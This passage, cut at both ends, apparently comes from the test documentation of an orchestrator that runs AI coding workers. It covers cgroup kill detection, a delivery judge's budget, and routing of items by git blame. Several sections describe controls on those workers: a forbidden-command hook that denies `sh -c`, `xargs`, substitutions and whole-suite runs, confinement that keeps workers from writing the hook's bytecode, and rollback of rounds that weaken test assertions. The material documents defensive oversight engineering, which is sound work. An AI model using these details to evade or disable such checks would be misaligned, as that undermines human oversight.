(`max_parallel` 3, each install held a moment so they overlap) make exactly one
install of `acceptance-validity-<sha12>`, beside the three writers' own, and all
six validation runs name that one tree, which is kept after the sets. A set
written later at the same commit installs nothing more. A first install that
fails is torn down and added again, and the set is valid: a failed build is
never memoised. On origin/main the three tests fail (one `acceptance-<k>-view`
install per set); with per-set trees restored all three fail, and with the
"installed here" shortcut removed two fail (re-checking the shared tree while
another set reads it breaks that set's validation).

## A measurement timeout is no verdict

`tests/test_measurement_timeout_no_verdict.py` pins five bars. A sleeping
tests command is driven through final conformance and is recorded unmeasured
with a typed reason, not as a failure. No code matches a timeout on summary
text. The recorded loop is replayed. A real failure still reaches repair. A
timed-out required axis never becomes a pass.

## A script that imports the orchestrator never compiles it

`tests/test_orchestrator_bytecode.py` (#516) runs the real hook, builder and
`claude_p` on a copy of leerie's code laid out as the container lays it out
(`leerie-image/` with `leerie-bytecode/` beside it, `orchestrator/`
read-only). That a pyc is what ran is shown by a pyc whose code prints a
marker the source never prints, and "nothing compiled" by `python -v` naming
no `.py` of the copy. It pins: the hook runs bytecode whose hash matches the
source; bytecode that disagrees (source edited, another interpreter's magic,
unchecked or timestamp flags, cut short, empty) never runs, and the matcher's
decision is the source's; no `sys.pycache_prefix` is set;
`_forbidden_command_hook_settings` writes the file named by the cache tag of
the interpreter the hook command names, 0644, and replaces a stale one; an
unwritable directory stops the run; outside the container nothing is built;
the real `claude_p` has the bytecode before the worker's guard returns; a
confined implementer's hook (`_worker_grants`, the Landlock shim) reads and
runs it and cannot write the directory; and the image makes
`/opt/leerie-bytecode` root-owned while the entry's rootful guard chowns it.
`tests/test_ec2_bake.py::test_bytecode_dir_is_made_leerie_owned_beside_the_image_copy`
pins the EC2 bake making it leerie-owned, beside the `/opt/leerie-image` copy.

## A kill is no verdict wherever the output reports it

`tests/test_resource_kill_anywhere_in_output.py` (#533) runs real bash under
real confinement through the real `_run_streaming`, whose tail is the last 40
lines. A command prints the container's kill signature (`bash: fork: retry:
Resource temporarily unavailable`) and then 200 more lines. It pins: the
baseline (`_capture_conformance_baseline`, the `measure_peak` path through
`_run_contained`) and a later `_measure_axes` (the `_run_streaming` path) record
the axis `measured: False`, `resource_killed`, not in `red_axes`; a held-out
file (`_run_acceptance_file`) is no verdict (`None`); the parse probe
(`_acceptance_parse_probe_run`) gives "killed by the container's limits"; and a
flood of 10,000 kill lines keeps one line in `kill_lines`. Each of the four
paths' kill-then-tail case has a control with the same 200 lines and no
kill, which stays a measured red (or `False`, or "failed before reaching the
parse check"). The baseline also pins a kill within the tail, still
`resource_killed`, and an output that names a missing file early on, still
red: the missing runner is still read on the tail. Against origin/main's
`leerie.py` the five kill cases that a tail loses (the four kill-then-tail
cases and the flood) fail and the six others pass; with the per-line
collection disabled the same five fail.

## A kill is read from the cgroup's kill counters

`tests/test_kill_from_cgroup_counters.py` (#549) runs the readers on the real
path (real bash and python, real confinement, the real `_run_contained`,
spawn gate and `_run_streaming`, the real `_capture_conformance_baseline`,
`_measure_axes`, `_run_acceptance_file` and `_acceptance_parse_probe`) with
only the broker socket (`_cgroup_request`) answered by a fake. A genuine
failure that prints a kill marker (a non-blocking read of an empty pipe:
`[Errno 11] Resource temporarily unavailable`, exit 1) with zero kill
counters is a measured red at the baseline and at a later measurement, a
failing held-out file (`False`) and a parse probe that "failed before
reaching the parse check". A command that prints nothing of a kill is no
verdict when its own pids denial, an ancestor limit's rise over its life, or
an `oom_kill` is counted; an ancestor count that did not rise is not its
kill; counters that cannot be read (all `-1`, one above `-1`, a broker
error) fall back to the kill text, and a counter that rose wins over one
that could not be read. `_kills_verdict` is pinned case by case. The real
`scripts/cgroup-broker.py`'s `kills` verb is run over fake cgroupfs trees: a
hierarchical kernel's ancestor `pids.events.local` sum, a kernel counting
the forking cgroup (no `.local`: nothing above is read), `-1` for an
unreadable file, the v1 layout (`memory.oom_control`, the pids hierarchy's
`pids.events`), and its reply parsed by the real `_cgroup_kills`. Against
origin/main fd4f9798, before the enrollment tests below, the file gave 26
failed, 5 passed and 4 errors (the five that pass are the three text
fallbacks, the ancestor count that did not rise, and the parse probe's OOM
case, whose output also carries the text); with `_kills_verdict` made to
return None (counters ignored) 21 failed and 14 passed.
The held-out file's kill is pinned for all three kinds (its own pids denial,
a limit above it, an `oom_kill`), and a cgroup whose name was used before
keeps its old counts out of the verdict: every counter is compared with its
own value before the spawn.

A kill is decided at one point, `_resource_killed`, for all three readers:
`_measure_blt` reaches it through `_axis_unmeasurable(full, ran)`. Reduced
to the text alone (`return _is_fork_exhaustion(text)`), it fails exactly 12
of the file's tests — the genuine-EAGAIN reds at the baseline and later, the
three uncounted-text kills and the baseline's, the rise beside an unreadable
counter, the held-out EAGAIN red and three held-out kills, and the parse
probe's genuine EAGAIN — where the earlier inline decision in `_measure_blt`
left its 7 untouched (the mutation failed 5).

A refused enrollment (broker `enroll` ERR) runs the command outside its
cgroup, so nothing the cgroup reports is the command's: with the kill text
printed, a later measurement is `resource_killed`, a held-out file None, and
`_run_contained` (with `measure`, and a `stat` reply carrying counts) returns
`killed` None, `contained` False, `oom_kill`/`pids_denied` 0 and `peak`
None. Two converses (enrolled): zero counters and the same text give
`killed` False, `contained` True; the same `stat` and `peak` replies are
the command's. The three refused-enrollment tests fail on bd53035c (the
zeros overruled the text: a measured red, `False`, `killed` False) and with
the refusal ignored in `_run_contained`; both converses pass on both. The
text-only `_resource_killed` above fails the same 12 of the 40-test file.
On origin/main a27c7419 the file gives 30 failed, 6 passed, 4 errors.

## A scoped command's operands are never bounded, and a command is never split

`tests/test_runner_operands_never_bounded.py` (#519, #558) runs on the real
path (real git, real pytest, `_measure_axes` → `_measure_blt` →
`_run_streaming`, confined) with only `claude_p` stubbed. `_blt_shell_argv`
keeps `["bash", "-c", cmd]` for a command that fits one argv string; past it,
real bash runs the loader form whole — `$0`, no positional parameters,
quoting, multibyte text, a here-document and the exit status as `bash -c`
gives them, none of the loader's names left — and the forbidden check still
reads the whole text. A 3,000-file selection (45, 60 and 90 characters a
path) is one launch, one report, its failing IDs and cases equal to a
control over the root directory. The far-leak tests (1,600 files of 90
characters, past 131,072 bytes) put state in the first file and read it in
the last: pollution is red and dependency green in one direct invocation, and
both `_measure_axes` and `_capture_failing_test_ids` give that same verdict
and those failing IDs. Against origin/main the four far-leak cases fail with
no verdict (`E2BIG`); against the batching attempt (`ac4dc732`) they fail
with the opposite verdicts. A launch that raises (lifted bound, a missing
working directory, a shim that cannot exec, a command past the whole
`ARG_MAX`) is `launch_failed`, never clean, against a green or a red
baseline; a capture past `ARG_MAX` is None and logs the `E2BIG`. The vitest
case (`LEERIE_TEST_VITEST_DIR`) runs the runner's own binary, 300 files of
450 characters, since `npx` fails past the same bound inside npm (#559).
With the long form disabled, 9 of the 10 far-leak, large-selection,
long-command and 2,700-file tests fail; the one that passes is the forbidden
check, which runs before any launch.

## The delivery judge cannot spend the fixing rounds' budget

`tests/test_delivery_judge_budget_share.py` pins DESIGN §13 *Judging cannot
spend the budget the fixing rounds need* (#631, #832) through the real
`_delivery_judge_unmet` over a real git tree whose diff adds 12 separate
hunks; only `claude_p` is scripted, as a judge that answers one hunk per
round (so every round asks every pending hunk again). The share bounds one
read, as a share of the calls left when it starts (`_delivery_judge_read`):
- with `max_total_workers` 50 and a 0.40 share, exactly 20 calls are
  charged, the gate ends in `DeliveryJudgeBudgetExceeded`, and the next
  fixing `bump_workers` is the run's 21st call;
- at the default cap the same gate pays its full 95 calls and returns no
  unmet item: the share is a backstop;
- a run with 33 of 50 calls made gives a read a bound of 6.8: 7 calls, then
  refused, whatever earlier judge calls (seeded 20) the run made;
- two healthy 95-call reads in a 400-call run both finish (bounds 160 and
  122), where a share of the whole run (160) refused the second;
- the issue's numbers (800 judge calls spent, 1,000 of 2,000 calls made):
  the read runs all 95 calls;
- three runaway reads in a row stop at 20, 12 and 8 calls, and a fixing
  call still has the pool;
- `_bump_delivery_judge_workers` refuses at exactly the read's bound,
  `share * (max_total_workers - worker_count)`, and a refusal moves no
  counter (parametrized over shares and pools).
`tests/test_delivery_detection.py::TestAJudgeCrashIsNeverMet` pins final
detection's side: a read refused at its bound is attempted once (not
retried), its record carries `refused_at`/`bound` and its items are unknown;
a resume re-asks a recorded refusal only when the new read's bound is larger
than `refused_at`.
Mutation: the bound put back on the run's total (`delivery_judge_worker_count`
against `share * cap`) fails 7 of the 13 budget tests; the no-retry arm
removed fails `test_a_read_refused_at_its_bound_is_not_retried`; the resume
always re-asking fails `test_a_resume_with_no_larger_bound_keeps_the_refusal`.

## A decision the fix adds is decided by code, and a break is checked twice

`tests/test_delivery_decisions.py` pins DESIGN §8 *A set over the code the
run adds is its diff's hunks, and every hunk is answered*, *A decision the
fix adds is decided by code from typed facts*, *A break stands only when a
second judgement of the code shown confirms it* and *A citation is
anchored on its file, its lines and its content* (#487), over real git
trees; only `claude_p` is scripted. Each rule is asserted on the value
`_delivery_decide_hunk`, `_delivery_decide_verdict` or the real
`_delivery_judge_unmet` returns:
- `defensive` breaks only on an `excluded_by` cite verifying outside the
  decision's own lines; an empty or unverified one is no violation;
- `swallowed` breaks unless the task (quoted backslash-insensitively) or
  text the project held before the run asks for it — never the run's own
  lines;
- a decision is the hunk's when its verified `at` overlaps it; one that
  overlaps none is set aside; an unverified `at` is no answer;
- a break counts only on the break check's `violates: true`; `false`
  withdraws it, a failed check is no answer, and the check's prompt holds
  only the rule and lines read from HEAD;
- the enumerator's `run_decisions` set lists every diff hunk, and the
  entries a round leaves unanswered are asked again in smaller calls.

Mutation-checked: skipping the check, counting `false` as a break,
requiring full containment, keeping backslashes in matching (of a file
or of the task), and accepting an unverified rule-out each turn at least
one test red.

## Re-drive ownership: line-level routing on real git

`tests/test_delivery_redrive.py::test_line_and_file_ownership_disagree_in_the_redrive`
drives `_run_delivery_redrive` end to end where the two ownership rules
disagree: `s1` touched `src/a.ts` (file-level it owns the file) but only line 2
is its own, line 1 predates the run. A process item citing line 1 routes to no
one and is recorded in `delivery_redrive.unrouted_items` with
`no_code_target`; the item citing line 2 routes to `s1`, so the single re-drive
group's prompt names only the written-line item.

`tests/test_process_item_typed_locations.py` pins `_redrive_location_owners`
on real git repos (no mocked blame):

- `test_real_git_unlisted_language_cite_routes_by_blame` and
  `test_real_git_unlisted_language_whole_file_fallback`: `.c` / `.sh` files,
  which no language table lists, route by blame for a line cite and
  whole-file (subtask files, then a kept re-drive group's diff) otherwise.
- `test_real_git_vendored_paths_never_route_test_paths_by_line`:
  `node_modules/` and `.venv/` paths route to no one, cited or whole-file; a
  `tests/` path routes by the cited line's writer, never whole-file (#685).
- `test_real_git_test_file_citation_routes_by_line_only`: a run-written test
  line routes to its writer; a pre-run line and a line-less location do not.
- `test_real_git_outside_subtask_commit_routes_to_no_one`: a line written by
  a commit in no subtask's set (a conformer's) routes to no one, though `s1`
  touched the file; `s1`'s own line in the same file still routes to `s1`.
- `test_real_git_line_of_an_unrouted_subtask_routes_to_no_one`: a line an
  unrouted subtask wrote through its own merge is never handed to another
  subtask that touched the file.
- `test_real_git_bracketed_path_blames_literally`: a path with `[` `]` is
  blamed to its owner (regression guard only; `git blame` takes one file,
  so it does not by itself prove `--literal-pathspecs`).
- `test_real_git_sha256_repo_routes`: a `--object-format=sha256` repo routes
  the same way (skipped where git cannot init one).

`tests/test_redrive_located_note_per_recipient.py` pins which cited lines a
located process note carries, through real `git blame`
(`_redrive_location_owners`) and `_redrive_route`: each recipient group gets
only the locations a member wrote (`s1`'s line to `s1`, `s2`'s to `s2`, even
within one file); a line blamed to a pre-run commit is shown to no group,
and one blamed to a conformer commit only to the group of the subtask whose
diff touches its file (#772); and a note routed only by a probe's owners
carries no location, the case the 2026-11-29 measurement of #480 found
handed to a subtask that never wrote it.

`tests/test_redrive_conformer_lines_owned.py` (#772) drives the real
`_run_delivery_redrive` (the `World` of `tests/test_delivery_redrive.py`)
with a `conformer:` commit on the run branch after both subtasks integrated:
a process item judged unmet at the conformer's line of `s1`'s file reaches
`s1` alone, carrying that location; one at the conformer's line of a file
no subtask touched reaches every routed subtask; one at a pre-run line is
the only `no_code_target`, and `_decide_outcome` states it as evidence that
"names no code this run wrote that a re-drive worker may change". In
`tests/test_process_item_typed_locations.py`,
`test_real_git_run_written_outside_subtask_commit_is_owned` pins the same
rule on real git, and `test_real_git_line_of_an_unrouted_subtask_routes_to_no_one`
that a non-routed subtask's integrate merge stays no one's.

A process item's shown probe whose import graph reaches no subtask's diff
(#795). `tests/test_shown_probe_contest.py`'s
`test_a_process_items_suite_probe_reaches_the_subtask_that_changed_code`
drives the real `_run_delivery_redrive` over that file's World with the
browser channel (`via_suite`) and s1's claim typed `process`: the spec
navigates the running application and imports no application source, yet
s1, the subtask with a change, is handed it, its fix makes it pass through
the suite (`probes_after` `pass`) and the item is met — on main the item was
recorded `no_code_target` with no implementer call. In
`tests/test_every_confirmed_finding_routed_or_typed.py`,
`test_a_process_items_probe_no_diff_imports_goes_to_every_changed_subtask`
pins two shapes, a probe importing nothing in-repo and one importing only a
module the run wrote outside every subtask's diff: round 1 drives `s1` and
`s2`, each note carrying the probe. The latter shape was the old
`probe_without_owner` case of `test_a_process_item_with_no_code_target_is_typed`,
removed because it pinned the defect. A unit test pins
`_redrive_probe_owners`: narrowed by the import graph (a kept group's files
included), else every subtask with a non-empty diff, `[]` only when none has
a change.

`tests/test_redrive_located_test_lines.py` (#685) drives the real
`_run_delivery_redrive` (the `World` of `tests/test_delivery_redrive.py`) with
a process item judged unmet at a line of a test file a subtask's integrate
merge added: the item reaches that subtask (not `no_code_target`), its prompt
names the cited-lines carve-out, and a round changing only the cited line is
kept, while one also rewriting an uncited assertion is rolled back as an
added-test breach; a comment-only fix at the cited line (the runner's
agreement stubbed, the restore real) is not put back. Unit cases pin
`_redrive_located_test_licence` on real git: a change or insertion inside or
beside the cited range is licensed; a change outside it, a deletion, a
non-process note or a line-less cite is not.

`tests/test_redrive_ci_located_test_layout.py` (#700) drives the real
`_run_ci_parity_final` (a real lint gate over the run's own test, red while
its imports are unsorted) and the real `_run_delivery_redrive` with a real
pytest, through `tests/test_comment_only_test_change.py`'s re-drive world: the
red gate's `unmet` entry carries the diagnostic its run printed; a round that
sorts the test's imports and lays it out again is kept
(`ci_layout_licensed`, no `added_test_breach`) and the check is green on the
final tree; the same round that also weakens an assertion, or swaps two
statements so a case's outcome changes (the runner's disagreement), is
rolled back as an added-test breach. Value cases pin `_layout_only_change`
on TypeScript and Python (order, whitespace, separators and a string's
quotes are layout; a literal, an operator, a comment, a skip, a tuple's comma
and a quote inside a string are not), and `_redrive_ci_test_licence` on real
git (a file a handed `ci_check` note names under its `cwd`, and no other).

`tests/test_redrive_ci_unclosable_run_test.py` (#958) drives the real
`_run_ci_parity_final` (a real lint gate over the run's own test, red on a
redeclared name — a fault whose fix is not layout) and the real
`_run_delivery_redrive` through `tests/test_delivery_redrive.py`'s World:
whether the worker commits nothing or fixes the run's test (a breach, given
back and rolled back), the check reaches one worker call (r1-g0), the later
group records `checks_settled` and is skipped `nothing_left`, the draws are
`{s1: 1}`, `ci_unclosable` and `ci_handed` hold exactly the settled
diagnostic, and the run is `unconverged` with the typed reason — which a
final tree red outside what was settled does not get. The converse: the same
check also red in `src/a.ts` is handed every round (`{s1: 2}`, no record);
and a first worker that raises `WorkerError` hands nothing (`ci_handed`
empty after it), so the next group (r1-g1) is still handed the check and it
is settled only after that one ran.
Value cases pin `_redrive_ci_unclosable` on real git (unhanded, a test the
base already had, production code, green, unread, located nowhere, a
coverage ratchet, the note's `cwd`) and `_redrive_ci_record_handed`.

## A run-written case counts as evidence only if it fails on the base

`tests/test_run_written_case_base_status.py` drives the real
`_run_written_case_base_status` over a real git repository and a real pytest,
confined as a measurement is: the run's own test files laid over the base's
code in a commit of the run's repository, rerun under B* in the kept
`cases-base` tree, give `fails` / `passes` / `not_run` per case (a file that
fails to load there is `not_run`, and does not silence the other files), with
every base rerun read and the same test content memoised. It pins that the
delivery check's `_verify_delivery_cite` verifies a run-written test citation
only through a case that fails on the base (`test_passes_on_base`,
`test_not_run_on_base`, `test_outside_case` otherwise), that such a citation
leaves a met unverified but is no mechanical unmet, and — on the coverage
detector's stand-in vitest, given per-case results — that only a base-failing
case's lines count as covered and a file with none is named in the note.
The memo is per file (#946, DESIGN §8 *Once per test content*):
`test_a_file_measured_for_one_set_is_not_measured_again_for_a_larger_one`
measures one test file, then a set holding it and a new one, and shows from
the files every runner call was handed that the second measurement runs only
the new file and returns the first file's entry unchanged (a third ask runs
nothing); `test_a_changed_test_helper_measures_the_file_again` shows that a
changed test helper laid over the base with a file makes it a new
measurement.
Three tests pin #589 (DESIGN §9 *Which failures are new*, step 2) from the
commands that really ran:
`test_the_tree_run_is_the_command_as_written_and_only_reruns_are_serial` here
and `test_the_base_form_run_is_the_command_as_written_and_only_reruns_are_serial`
(`tests/test_existing_behaviour_base_form.py`) show that a run that only finds
what B* measures is the repository's command exactly as written, while every
B* rerun is that command with `-p no:xdist`. In
`tests/test_integration_repair_loop.py`,
`test_only_the_head_run_is_the_command_as_written` shows that the merged
head's first run is not serial, while each parent's run (its failure rules a
candidate out) and every confirm and overlay are serial.
Where a real vitest is installed (`LEERIE_TEST_VITEST_DIR`) it also pins, on
two case names one ending the other, that the base status tells them apart
and `_vitest_case_pattern` selects the base-failing one alone (the same
pattern unanchored selects both).

Pre-registration amendment 1 (a file the base cannot load) is pinned there too,
on the same real git and pytest: a run-added module's test whose file fails to
load on the base gets one more B* pass with its head really rerun, interleaved
with the base's (`t-unloaded-base1`, `-final2`, …), and counts (`new_on_head`,
a citation `ok`, and on the stand-in vitest it covers the new module: share
0.0, nothing uncounted) only when the head passed it in every rerun; the same
file whose case fails on the head reads `test_not_run_on_base`. A run-written
file importing a dependency neither side has (`head_load_error`) verifies
nothing and covers nothing: before the amendment it carried no case at all, so
a quote into it verified `ok` and coverage ran it whole. A load error naming no
file admits nothing (`_load_error_files`, `_case_evidence_view`).

A case the run left as it was counts as an existing test does (DESIGN §8 *A
case the run left as it was counts as an existing test does*), pinned there on
the real path: on the stand-in vitest, a subtask that only re-indents a line
its test file's pre-existing, base-passing case executes, and adds a
base-passing case to that file, goes through the real
`_redrive_uncovered_subtasks` with no round (`rounds == []`, `final ==
"covered"`, share 0.0, no untested line) — before the rule its file's every
case had to fail on the base and both rounds were spent, which the test shows
(two re-drive notes). The same subtask with the old case rewritten leaves the
line uncovered; a citation of an edited pre-existing case reads
`test_passes_on_base`, of an untouched one `ok`. `_unchanged_case_ids` is
pinned on its layout rule: an edited body, a case appended after the last
one (not "up to the next declaration"), a new case whose short name lies in an
old body, a name found twice, a language with no closer line, a file absent
at the base, a declaration that continues a statement begun above (a title on
its own line under a parameter table: a body or table edit reads changed), and
the lines just above a declaration (a decorator's parameter list). Undoing the
rule (`_unchanged_case_ids` returning nothing) fails 11 of the 14 tests it
touches (the 12 added with it and the 2 it changed); the 3 that pass assert
that a case reads changed. Against the code before it, all 14 fail.
`test_no_kept_base_rerun_stands_in_for_a_measured_one` pins that the
measurement's base reruns are all real: B\*'s kept rerun history
(`_base_rerun_served`, `_record_base_rerun`) is neither read nor written under
`memoize=False`, since a kept rerun has no report to read a case's status or a
load error from; with that gate dropped the test fails.
Only what can change a verdict is measured, and every rerun that finished
keeps its say (#610), on the same real git and pytest:
`test_a_case_the_run_left_as_it_was_is_never_rerun_on_the_base` and
`test_a_run_that_changed_no_case_reruns_nothing_on_the_base` read from the
commands that really ran that a file whose only change is a comment outside
every case is never on a base rerun's command line (and a run with no other
test file runs only the tree's own run), its case in `unchanged` with no base
status; `test_a_base_rerun_with_no_report_takes_nothing_from_the_ones_that_finished`
withholds the second base rerun's report (as a budget cut does) and the first
still gives every case its status;
`test_a_head_rerun_with_no_report_leaves_the_finished_ones_their_say` does the
same to the last head rerun of the pass over a file the base cannot load, and
the case still reads `new_on_head`; and
`test_a_case_no_finished_base_rerun_measured_has_no_status` pins that a rerun
with no report is still no verdict. Against `origin/main` the first four fail
and the last passes, as it should. Restoring `todo = sorted(seen)` fails 7 of
9 tests (the 5 added and the 4 existing ones changed because an unchanged case
no longer carries a base status); restoring the `pairs_required` floor
fails 2 (the two missing-report tests). The #589 command test now compares
the base command's file set, since the files' order is B\*'s shortest-first
sizing by recorded duration.
`test_a_decision_in_a_run_written_test_file_is_located_not_gated` pins that
the rule governs a citation as evidence only (#561's decisions over the run's
hunks met it on rebase): over the same real measurement, a decision whose `at`
is an import in no case and whose `excluded_by` is a base-passing case's line
gives `_delivery_breaks` the `defensive` break on those lines, and
`_delivery_decide_hunk` reads `unmet` / `met` by its check, while
`_verify_delivery_cite` still reads the two cites `test_outside_case` /
`test_passes_on_base`. With `_delivery_breaks` reading `_verify_delivery_cite`
instead of `_delivery_cite_located` it fails (`None` for the breaks).
`test_a_whole_diff_item_is_answered_by_its_hunks_own_lines` (parametrized
over `run_additions` and `run_decisions`) pins #612 on the real
`_delivery_judge_unmet` over the same real measurement, only `claude_p`
stubbed: an item over the run's whole diff, its judge answering every hunk
`met` by the first line the hunk adds — for the two whole run-written test
files an import above every case (`test_outside_case` as evidence), on
`run_decisions` one of them as a decision's `at` — is answered by its first
call: one judge call showing all six entries, one sample, the item met, no
`not_inspected`. Before the fix (and with `_delivery_entry_cite_status`'s
own-hunk branch disabled) both cases fail: each sample asks the two hunks
again over `d1_pack_items` rounds and the item ends unknown.
`test_the_base_status_rule_still_holds_off_the_entrys_own_hunk` pins the
rule's scope: the header import and a base-passing case inside the entry's
hunk read `ok` for that entry, but the import answering a declared entry
reads `test_outside_case` and the base-passing case cited for another
file's hunk `test_passes_on_base`; a fabricated quote inside the hunk stays
`absent` (a mechanical unmet); `_delivery_answered_entries` and
`_delivery_screen_sample` answer only the own-hunk part; a decided part
whose decision is on the header answers its hunk. With the own-hunk branch
disabled it fails.
`test_a_hunk_answered_by_its_own_lines_leaves_a_worker_only_met_to_a_person`
pins that `_mark_worker_only` reads a part's citations as the screen does
(`_uncited_worker_commands` through `_delivery_entry_cite_status`): a met
whose hunk part is answered by its own lines and whose other part rests
only on a worker's `RECORD` entry is `record_worker_only` with that
command, not `part_uncited`. With `_mark_worker_only` not passing the
checklists it fails.
`test_a_quote_with_a_backslash_finds_the_line_it_matched` pins `_quote_span`
normalising lines as the quote is (`_delivery_cite_norm`); with `_scope_norm`
on the lines no run of lines holds the quote, so it is read at no line instead
of line 4.

`tests/test_multiline_cite_stands_on_its_start.py` (DESIGN §8 *A citation
stands on the lines its quote starts on*, #957) drives the real
`_verify_delivery_cite` and `_cite_whole_lines` over a real git repository,
with only the base measurement's `base_status` given: a run-written file with
case A failing on the base and case B passing there, each with a two-line
body. A two-line quote of B cited from inside the slack is
`test_passes_on_base` (it was `ok`: the span's start, in A); a quote of A
cited one line early is `ok` (it was `test_outside_case`: the span's start,
above every case); a drifted quote is read at its own lines; a quote the judge
rewrapped onto one line stands on the two lines it spans; `_cite_whole_lines`
returns the whole lines a multi-line quote spans (it was None); and
`_quote_span`'s values: the first run holding the quote, the whole file when
the span searched lacks it, None when no run holds it. Six of its seven tests
fail on origin/main and with `_quote_span` reverted to the single-line lookup
falling back to the span's start; the seventh, a quote of A at its exact
lines, is the control.

`tests/test_parametrized_case_declaration.py` (DESIGN §8 *Citations*, #967)
pins where a parametrized case is declared when its runner substitutes the
parameter into the title (`"… (%s)"` reported as `… (reject)`). Two tests drive
the real `_verify_delivery_cite` over a real git repository holding a vitest
`it.each` file, with only `base_status` given: with both instances failing on
the base, a citation of the title line and of an assertion in its body is
`ok` (on origin/main the case was declared nowhere, so the citation read the
plain case above it); with both passing, `test_passes_on_base`, while the
plain case above, failing there, stays `ok`. The rest pin
`_case_declarations` values: every instance on its title line, the parameter
table above declaring nothing; JUnit `{0}`, jest `$name` and `%i`, Ruby
`#{}` and `<flag>` titles whose every trailing part ends in a substituted
value; a parameter value alone in the table not taking the title's place; a
`describe.each("flags %s")` suite title taking neither a plain case's line
nor a nested `it.each`'s (the case that ranks a declaration by the text it
spells out, not by the longest part it reads as); and `_unchanged_case_ids`
locating an unchanged parametrized case in both versions. Eleven of its 13
tests fail on origin/main and with the declaration-form match disabled; the
other two, a title whose fixed text differs and a lone `:` that is no
placeholder, are controls that declare nothing either way.

`tests/test_member_entry_answered_by_its_own_file.py` (DESIGN §8 *So does a
part's citation of the file its own member entry lists*, #891) pins the same
rule for a set's members, over a real git tree with a hand-built
`_ExecutedRecord` base status for the run's test file's blob (one case fails
on the base, one passes), so it runs where the real base measurement above
cannot. `test_a_search_member_in_a_run_written_test_file_is_answered`
(parametrized: the search hit's import line, and a base-passing case of the
same file) drives the real `_delivery_judge_unmet`, only `claude_p` stubbed:
the enumerator's search lists the test file at its import line, the judge
cites the member's own file, and the item is met in one call and one sample,
nothing uninspected, no gap. On origin/main each sample re-asked the member
entry and the item ended `uninspected 3`, listed for a person.
`test_every_entry_kind_with_a_place_is_answerable_by_its_own_lines` derives
the guard from what the real `_delivery_enumeration` emits: every entry with
a place in the test file (an added hunk, a search hit, a listed member with
and without a line) is answered `ok` by a citation of its own lines that as
evidence verifies nothing, a fabricated quote there stays `absent`, and the
declared parts, the other file's hunk and an `unlisted` set's entries keep
`test_outside_case` / `test_passes_on_base`. All three fail on origin/main
and with `_delivery_entry_place`'s member branch returning None.
`test_a_member_is_answered_only_in_its_own_repository` pins the place's
repository at several repositories (IMPLEMENTATION *Stage 3* *The `repo`
field*): two repositories of a workspace hold the same run-written test file,
and a citation of the member's own import line is `ok` only when its `repo`
is the member entry's; the same lines cited in the other repository are
outside the place and keep `test_outside_case`. With the `repo` comparison
removed from `_delivery_entry_cite_status` the other repository's citation
answers the member `ok` and the test fails.

## A decision from surface text breaks only on a witness

`tests/test_delivery_text_reads.py` pins DESIGN §8 *A decision from surface
text breaks only on a witness* (#557), over a real git tree whose run adds a
match on text it rendered itself; only `claude_p` is scripted:
- a decision's `text_read` whose `source` and `witness` verify, whose
  `token` is in its `at` quote and whose `misread` agrees with
  `misread_kind` is a `surface` break, `excluded` the source and witness
  spans; `missed_match` breaks too;
- eleven ways short of that — no `text_read`, no or an unverified witness,
  a source that is a record cite or not on HEAD, a token not in `at` or
  blank, an empty misread, a misread contradicting its kind, an unknown
  kind — break nothing, and the hunk is met;
- the break check's prompt holds the `surface` rule and the decision,
  typed-source and witness lines read from HEAD, never the judge's token,
  misread or `handles`;
- the real `_delivery_judge_unmet`: a judge's `met` on a witnessed read is
  confirmed unmet in all three samples when the check says `violates`, met
  when it withdraws, and a read with no witness is never checked;
- `_relative_cites` makes every decision cite (`at`, `excluded_by`,
  `text_read`'s `source` and `witness`) relative to the judge's checkout,
  leaving `TASK` cites alone.

On origin/main the real-path test fails by value (`[] == [0]`). Mutation-
checked: dropping the `surface` break turns 5 tests red; skipping the
witness check turns 7 red.

## A falsifier's shell runs its probe and reads

`tests/test_falsifier_probe_shell.py` (DESIGN §8 *A falsifier's shell runs
its probe and reads*, issue #622) runs the real `_falsify_items` on the
synthetic pytest repository of `tests/test_regression_item_falsified.py`,
only `claude_p` and the TS AST facts stubbed. Inside the sample, after it
writes its probe and a lead, the settings are built as `claude_p` builds
them (`_worker_guard` for the call's own tools and worker) and the real
`scripts/forbidden-command-hook.py` decides real PreToolUse events in the
sample's own checkout.

- Denied, each with the reason naming the repository's scoped form: the
  tracked test file alone or beside the probe, the whole suite, the root,
  a file list in a shell variable (the #622 shape), a loop over test
  files, a background batch, a substitution, `sh -c`, `xargs`, and an
  ad-hoc interpreter call.
- Let through: the probe (with options and a `::case`), the probe after a
  `cd` into its directory, a lead, `git diff`, and reads.
- The deny reason is one of the notices `_worker_guard` sends the same
  worker (#292); no other acting worker gets the payload or the notice;
  the real `claude_p` argv of a falsifier carries the grant built from
  the repository's `test_scoped`.

Against origin/main's code 3 of the 5 are red (the let-through test and the
other-workers test hold there too). Mutation-checked: turning the hook's
deny off turns 2 red; `_names_tracked_test` always False turns 1 red.

## A "no regressions" item is always a falsifier item, confirmed base against head

`tests/test_regression_item_falsified.py` (DESIGN §8 *A test outcome is the
failing-test-ID diff's to settle*, issue #485) runs on a synthetic pytest
repository. It uses the real `_falsify_items` and its gates, the held-out
runner, the flip runner (`_redrive_probe_flips`), `_run_delivery_detection`,
`_redrive_recheck_items` and `_ratchet_run_watch`. Only `claude_p` and the
TS AST facts are stubbed, plus `_redrive_probe_flips` where a test needs a
given flip result or a raise (named in its docstring).

- An item typed `execution` / `check: test_id_diff` is a falsifier item. It
  gets the leads (the run's changed non-test hunks and the verified review
  `regression` findings) and no other item does. With no leads, the payload
  is byte for byte unchanged. The no-work falsifier leaves such an item
  out (the run's start has no change to regress), and the observability
  judge is never asked about it.
- A probe is confirmed only when it passes on the run's start and fails
  under B\* on the final commit. A probe failing on both is no regression.
  Without a known start, nothing is confirmed.
- Detection holds a confirmed regression unmet though the diff reads met,
  and resettling keeps it unmet. A re-check on a new head re-runs only a
  confirmed sample's probe.
- An unmeasured base check is no verdict:
  - The reason names each unmeasured side with the runner's typed reason,
    including `case_not_run`: the final commit's report does not list the
    case.
  - A raised `subprocess.TimeoutExpired`, `WorkerError` or other exception
    is recorded with a typed reason and never the raised text.
  - Real detection lists the item under "Needs human verification".
- The probe stores:
  - A sample the base check rejects never touches a store an earlier
    confirmed sample saved, which a re-check and the ratchet's watch read,
    and leaves nothing behind.
  - A confirmed sample's content-named store (`<name>-<_probe_digest>`) is
    the only one left: the per-sample scratch store is removed.
- The ratchet's watch reads a case its commit never ran as no verdict: the
  row is unmeasured and not accepted.
- `_regression_hunks` diffs a renamed file as its old and new path, so only
  the edited lines are shown. A file name git cannot decode still reaches
  the hunks.
- Every item carrying a test outcome, the whole item or a part its
